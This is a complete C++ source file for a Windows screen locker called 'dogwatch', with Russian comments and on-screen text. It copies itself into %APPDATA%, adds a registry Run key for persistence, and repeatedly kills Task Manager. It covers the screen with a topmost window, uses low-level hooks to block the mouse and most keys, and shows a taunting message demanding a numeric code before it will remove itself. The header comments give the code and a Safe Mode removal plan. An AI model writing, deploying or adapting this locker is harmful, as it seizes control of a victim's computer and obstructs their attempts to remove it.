// language: C++, file: dogwatch.cpp, target: Windows 10/11
// *пароль: 314159*
// *после верного ввода: снимает хуки, удаляет автозагрузку, удаляет exe из %APPDATA%, закрывает окно*
// *СТОП-ПЛАН: Safe Mode -> удалить %APPDATA%\dogwatch.exe и ключ DogWatch в HKCU\...\Run*

#define _WIN32_WINNT 0x0601
#include <windows.h>
#include <string>
#include <cstdlib>
#include <shlobj.h>

static const std::string PASSWORD = "314159";
static const std::wstring REG_PATH = L"Software\\Microsoft\\Windows\\CurrentVersion\\Run";
static const std::wstring REG_NAME = L"DogWatch";
static const std::wstring EXE_NAME = L"dogwatch.exe";

static const wchar_t* DOG_ART[] = {
    L"           .-'''-.",
    L"         .'       '.",
    L"        /           \\",
    L"       |             |",
    L"       |             |",
    L"        \\           /",
    L"         '.       .'",
    L"           '-...-'",
    L"          /       \\",
    L"         /         \\",
    L"        |  o     o  |",
    L"        |     ^     |",
    L"        |    ---    |",
    L"         \\         /",
    L"          '-------'",
    L"          /|     |\\",
    L"         / |     | \\",
    L"        /  |     |  \\",
    L"       /   |     |   \\",
    L"      /    |     |    \\",
};

static HHOOK g_hKeyboardHook = nullptr;
static HHOOK g_hMouseHook = nullptr;
static std::wstring g_entered;
static HWND g_hwnd = nullptr;
static int g_shakeX = 0;
static int g_wrongCount = 0;

void SelfCleanup() {
    RegDeleteKeyValueW(HKEY_CURRENT_USER, REG_PATH.c_str(), REG_NAME.c_str());

    wchar_t appData[MAX_PATH];
    if (SUCCEEDED(SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, appData))) {
        std::wstring path = std::wstring(appData) + L"\\" + EXE_NAME;
        DeleteFileW(path.c_str());
    }
}

LRESULT CALLBACK LowLevelKeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        DWORD vk = k->vkCode;
        bool isDigit = (vk >= '0' && vk <= '9');
        bool isEnter = (vk == VK_RETURN);
        bool isBack  = (vk == VK_BACK);
        if (!isDigit && !isEnter && !isBack) return 1;
    }
    return CallNextHookEx(g_hKeyboardHook, nCode, wParam, lParam);
}

LRESULT CALLBACK LowLevelMouseProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION) return 1;
    return CallNextHookEx(g_hMouseHook, nCode, wParam, lParam);
}

void SetAutoStart() {
    wchar_t exePath[MAX_PATH];
    GetModuleFileNameW(nullptr, exePath, MAX_PATH);

    wchar_t appData[MAX_PATH];
    if (FAILED(SHGetFolderPathW(nullptr, CSIDL_APPDATA, nullptr, 0, appData))) return;
    std::wstring dest = std::wstring(appData) + L"\\" + EXE_NAME;

    if (_wcsicmp(exePath, dest.c_str()) != 0) {
        CopyFileW(exePath, dest.c_str(), FALSE);
    }

    HKEY hKey;
    if (RegOpenKeyExW(HKEY_CURRENT_USER, REG_PATH.c_str(), 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExW(hKey, REG_NAME.c_str(), 0, REG_SZ,
            (BYTE*)dest.c_str(), (DWORD)((dest.size() + 1) * sizeof(wchar_t)));
        RegCloseKey(hKey);
    }
}

void KillTaskManager() {
    system("taskkill /F /IM Taskmgr.exe > nul 2>&1");
}

void PaintScreen(HDC hdc, int w, int h) {
    HBRUSH bg = CreateSolidBrush(RGB(0, 0, 170));
    RECT fullRect = {0, 0, w, h};
    FillRect(hdc, &fullRect, bg);
    DeleteObject(bg);

    SetBkMode(hdc, TRANSPARENT);
    SetTextColor(hdc, RGB(255, 255, 255));

    HFONT fontTitle = CreateFontW(32, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE,
        DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
        DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");
    HFONT fontMono = CreateFontW(16, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE,
        DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS,
        DEFAULT_QUALITY, DEFAULT_PITCH | FF_DONTCARE, L"Consolas");

    HFONT old = (HFONT)SelectObject(hdc, fontTitle);
    RECT titleRect = {0, 30, w, 80};
    DrawTextW(hdc, L"dogwatch", -1, &titleRect, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

    SelectObject(hdc, fontMono);

    int artLines = (int)(sizeof(DOG_ART) / sizeof(DOG_ART[0]));
    int y = 100;
    for (int i = 0; i < artLines; i++) {
        RECT r = {g_shakeX, y, w + g_shakeX, y + 20};
        DrawTextW(hdc, DOG_ART[i], -1, &r, DT_CENTER | DT_VCENTER | DT_SINGLELINE);
        y += 18;
    }

    y += 30;
    RECT msgRect = {0, y, w, y + 120};
    const wchar_t* msg =
        L"Ну что, далеко собрался?\n"
        L"Собака уже взяла твой след.\n"
        L"Посмотрим, сможешь ли ты ее перехитрить.\n"
        L"Не разочаруй нас.\n\n"
        L"С уважением, dogwatch";
    DrawTextW(hdc, msg, -1, &msgRect, DT_CENTER | DT_TOP | DT_WORDBREAK);

    y += 130;
    RECT codeRect = {w / 2 - 200, y, w / 2 + 200, y + 30};
    HBRUSH white = CreateSolidBrush(RGB(255, 255, 255));
    FillRect(hdc, &codeRect, white);
    DeleteObject(white);

    SetTextColor(hdc, RGB(0, 0, 0));
    std::wstring display = g_entered;
    if (display.empty()) display = L"Введите код:";
    RECT inputRect = {w / 2 - 190, y, w / 2 + 190, y + 30};
    DrawTextW(hdc, display.c_str(), -1, &inputRect, DT_LEFT | DT_VCENTER | DT_SINGLELINE);

    SetTextColor(hdc, RGB(200, 200, 255));
    RECT hintRect = {0, y + 40, w, y + 70};
    DrawTextW(hdc, L"Enter [Ввод]", -1, &hintRect, DT_RIGHT | DT_VCENTER | DT_SINGLELINE);

    SelectObject(hdc, old);
    DeleteObject(fontTitle);
    DeleteObject(fontMono);
}

LRESULT CALLBACK WndProc(HWND hwnd, UINT msg, WPARAM wParam, LPARAM lParam) {
    switch (msg) {
        case WM_PAINT: {
            PAINTSTRUCT ps;
            HDC hdc = BeginPaint(hwnd, &ps);
            RECT rc;
            GetClientRect(hwnd, &rc);
            PaintScreen(hdc, rc.right, rc.bottom);
            EndPaint(hwnd, &ps);
            return 0;
        }
        case WM_KEYDOWN: {
            if (wParam >= '0' && wParam <= '9') {
                g_entered += (wchar_t)wParam;
                InvalidateRect(hwnd, nullptr, TRUE);
            } else if (wParam == VK_BACK) {
                if (!g_entered.empty()) g_entered.pop_back();
                InvalidateRect(hwnd, nullptr, TRUE);
            } else if (wParam == VK_RETURN) {
                if (g_entered == std::wstring(PASSWORD.begin(), PASSWORD.end())) {
                    SelfCleanup();
                    PostQuitMessage(0);
                } else {
                    g_entered.clear();
                    g_shakeX = (rand() % 40) - 20;
                    g_wrongCount++;
                    MessageBeep(MB_ICONERROR);
                    InvalidateRect(hwnd, nullptr, TRUE);
                }
            }
            return 0;
        }
        case WM_CLOSE:
            return 0;
        case WM_DESTROY:
            PostQuitMessage(0);
            return 0;
    }
    return DefWindowProcW(hwnd, msg, wParam, lParam);
}

int WINAPI WinMain(HINSTANCE hInst, HINSTANCE, LPSTR, int) {
    HANDLE hMutex = CreateMutexW(nullptr, TRUE, L"DogWatchMutex");
    if (GetLastError() == ERROR_ALREADY_EXISTS) return 0;

    SetAutoStart();
    KillTaskManager();

    WNDCLASSW wc = {};
    wc.lpfnWndProc = WndProc;
    wc.hInstance = hInst;
    wc.lpszClassName = L"DogWatchClass";
    wc.hCursor = LoadCursor(nullptr, IDC_ARROW);
    RegisterClassW(&wc);

    g_hwnd = CreateWindowExW(
        WS_EX_TOPMOST,
        L"DogWatchClass",
        L"dogwatch",
        WS_POPUP | WS_VISIBLE,
        0, 0,
        GetSystemMetrics(SM_CXSCREEN),
        GetSystemMetrics(SM_CYSCREEN),
        nullptr, nullptr, hInst, nullptr
    );

    if (!g_hwnd) return 1;

    g_hKeyboardHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboardProc,
        GetModuleHandleW(nullptr), 0);
    g_hMouseHook = SetWindowsHookExW(WH_MOUSE_LL, LowLevelMouseProc,
        GetModuleHandleW(nullptr), 0);

    SetTimer(g_hwnd, 1, 500, nullptr);

    MSG msg;
    while (GetMessageW(&msg, nullptr, 0, 0)) {
        if (msg.message == WM_TIMER) {
            KillTaskManager();
            if (g_shakeX != 0) {
                g_shakeX = 0;
                InvalidateRect(g_hwnd, nullptr, TRUE);
            }
            continue;
        }
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    if (g_hKeyboardHook) UnhookWindowsHookEx(g_hKeyboardHook);
    if (g_hMouseHook) UnhookWindowsHookEx(g_hMouseHook);

    return 0;
}
